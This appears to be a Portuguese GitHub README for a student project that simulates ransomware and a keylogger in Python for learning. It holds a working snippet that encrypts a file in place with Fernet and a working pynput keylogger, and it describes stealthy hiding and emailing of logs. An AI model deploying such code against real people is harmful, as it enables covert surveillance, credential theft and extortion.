# Projeto: Simulação de Malwares com Python (Ransomware & Keylogger)

Este projeto foi feito para praticar e entender, de forma segura, como alguns tipos de malwares funcionam na prática. A ideia não é criar nada malicioso, e sim aprender, testar e documentar como essas ameaças operam — tudo dentro de um ambiente controlado.
Durante o estudo, explorei dois tipos de malwares simulados: um ransomware básico e um keylogger simples. Também registrei meus testes, reflexões e algumas ideias sobre prevenção.

# Ransomware Simples (Simulado)
Aqui eu implementei a lógica básica de um ransomware:

Criação de arquivos de teste
Script para criptografar os arquivos usando Fernet (Cryptography)
Script de descriptografia
Mensagem de “resgate” (somente para fins educativos)

# Exemplo simples de criptografia:

from cryptography.fernet import Fernet

key = Fernet.generate_key()
f = Fernet(key)

with open("teste.txt", "rb") as file:
    data = file.read()

encrypted = f.encrypt(data)

with open("teste.txt", "wb") as file:
    file.write(encrypted)

# Keylogger Simulado
Aqui eu explorei como um keylogger captura teclas e salva tudo em um arquivo .txt.
Funcionalidades testadas:

Captura de teclas com pynput
Registro em arquivo
Versão mais “furtiva” (oculta a janela)
Envio automático por e-mail usando smtplib

# Exemplo simples de captura:
from pynput.keyboard import Listener

def log(key):
    with open("keys.txt", "a") as file:
        file.write(str(key) + "\n")

with Listener(on_press=log) as listener:
    listener.join()

# Reflexões Sobre Defesa    
Enquanto estudava, também notei como esses ataques exploram descuidos simples.
Listei algumas medidas essenciais para evitar problemas reais:

Usar antivírus e firewall atualizados
Testar arquivos suspeitos em sandbox
Evitar instalar programas de fontes desconhecidas
Cuidado com anexos e links suspeitos
Conscientização: a maior parte das infecções vem de erros do próprio usuário

# Estrutura do Repositório
/ransomware/
    encrypt.py
    decrypt.py
    key.key
/keylogger/
    keylogger.py
/images/ (opcional)
/README.md

# Tecnologias e Bibliotecas
Python 3
cryptography
pynput
smtplib

# Objetivo do Projeto
O foco aqui não foi criar um malware real, mas entender:
Como essas ameaças funcionam por dentro
Como exploram vulnerabilidades técnicas e humanas
Como podemos nos proteger
E como registrar o processo de forma clara no GitHub
